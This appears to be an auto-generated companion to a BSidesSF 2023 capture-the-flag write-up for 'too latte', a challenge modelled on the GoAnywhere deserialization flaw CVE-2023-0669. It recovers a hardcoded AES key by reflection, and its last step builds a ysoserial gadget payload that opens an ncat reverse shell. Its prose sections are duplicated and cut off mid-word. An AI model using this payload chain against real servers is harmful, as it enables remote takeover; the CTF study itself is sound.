# too latte

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CF62AA0D8AFD8FB2`
> Repository: BSidesSF/ctf-2023-release
> Original path: too-latte/solution/writeup.md
> Source: https://github.com/BSidesSF/ctf-2023-release/blob/d70810417443c014be4496ece97787db2d75e7ee/too-latte/solution/writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `aes`
**Platform:** CTF 2023 Release
**Difficulty:** 

## Description

too-latte is based almost entirely on CVE-2023-0669, which is an unsafe deserialization vulnerability in Fortra's GoAnywhere MFA software. I modeled all the vulnerable code off, as much as I could, that codebase. It's obviously themed quite differently. If you use a tool like jadx to unpack the servlets, you'll find, through some layers of indirection, this code in TokenWorker.java (that operates on the token parameter): The decode function decodes the token parameter from Base64. The decrypt function decrypts the token with a static key. The actual decryption code is under several layers of indirection, because Java is Java, but the TokenEncryptor class has a key, IV, and algorithm: Instead of figuring out what to do, we can write our own code to call that function the way we did in flat-white-extra-shot: Then compile and execute it, using the included .jar file: Now that we have all th

## Concept

too-latte is based almost entirely on CVE-2023-0669, which is an unsafe deserialization vulnerability in Fortra's GoAnywhere MFA software. I modeled all the vulnerable code off, as much as I could, that codebase. It's obviously themed quite differently. If you use a tool like jadx to unpack the servlets, you'll find, through some layers of indirection, this code in TokenWorker.java (that operates on the token parameter): The decode function decodes the token parameter from Base64. The decrypt function decrypts the token with a static key. The actual decryption code is under several layers of indirection, because Java is Java, but the TokenEncryptor class has a key, IV, and algorithm: Instead of figuring out what to do, we can write our own code to call that function the way we did in flat-white-extra-shot: Then compile and execute it, using the included .jar file: Now that we have all th

## Objective

Reproduce the documented solution for too latte and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, curl, netcat, file, openssl, jadx

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```java
public static String unbundle(String token, KeyConfig keyConfig) throws Exception {
    token = <REDACTED_SECRET>, token.indexOf("$"));

    return new String(decompress(verify(decrypt(decode(token.getBytes(StandardCharsets.UTF_8)), keyConfig.getVersion()), keyConfig)), StandardCharsets.UTF_8);
  }
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```java
private static final byte[] IV = {1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16};
    private static final String KEY_ALGORITHM = "AES";
    private static final String CIPHER_ALGORITHM = "AES/CBC/PKCS5Padding";

    // [...]

    // This actually gets a key
    private byte[] getInitializationValue() throws Exception {
      return SecretKeyFactory.getInstance("PBKDF2WithHmacSHA1").generateSecret(new PBEKeySpec(new String("cafelatteTokenP@$$wrd".getBytes(), "UTF-8").toCharArray(), new byte[]{12, 56, 72, 86, 73, 99, 35, 44, 35, 97, 45, 45, 89, 23, 33, 67}, 3392, 256)).getEncoded();
    }
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```java
import java.lang.reflect.Method;
import java.util.Arrays;

public class GetKey {
  public static void main(String[] args) throws Exception {
    Method method = org.bsidessf.ctf.toolatte.TokenEncryptor.class.getDeclaredMethod("getInitializationValue");
    method.setAccessible(true);
    byte []key = (byte[])method.invoke(null);
    System.out.println(Arrays.toString(key));
  }
}
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** $ javac -cp .:./TooLatte.jar GetKey.java
$ java -cp .:./TooLatte.jar GetKey
[-48, 63, 50, 98, -65, -28, -41, -100, -93, -34, -28, -105, -49, -1, 22, -54, 125, -117, -46, 123, -78, -120, -11, 104, -35, -98, 61, 65, -11, -55, 79, -20]

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```java
private static byte[] verify(byte[] data, KeyConfig keyConfig) throws Exception {
    ObjectInputStream objectInputStream = null;
    PublicKey publicKey = getPublicKey(keyConfig);
    ObjectInputStream objectInputStream2 = new ObjectInputStream(new ByteArrayInputStream(data));

    SignedObject signedObject = (SignedObject) objectInputStream2.readObject();

    if (!signedObject.verify(publicKey, Signature.getInstance("SHA512withRSA"))) {
        throw new IOException("Unable to verify signature! Did you send us a Token Request by mistake?");
    }

    byte[] outData = ((SignedContainer) signedObject.getObject()).getData();
    if (objectInputStream2 != null) {
        objectInputStream2.close();
    }
    return outData;
  }
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```bash
java -jar ./ysoserial-0.0.6-SNAPSHOT-all.jar CommonsBeanutils1 'ncat -e /bin/bash {target_ip} 4444' > /tmp/javapayload.ser
```

## Source

- Repository: `BSidesSF/ctf-2023-release`
- Path: `too-latte/solution/writeup.md`
- Commit: `d70810417443c014be4496ece97787db2d75e7ee`
- URL: https://github.com/BSidesSF/ctf-2023-release/blob/d70810417443c014be4496ece97787db2d75e7ee/too-latte/solution/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
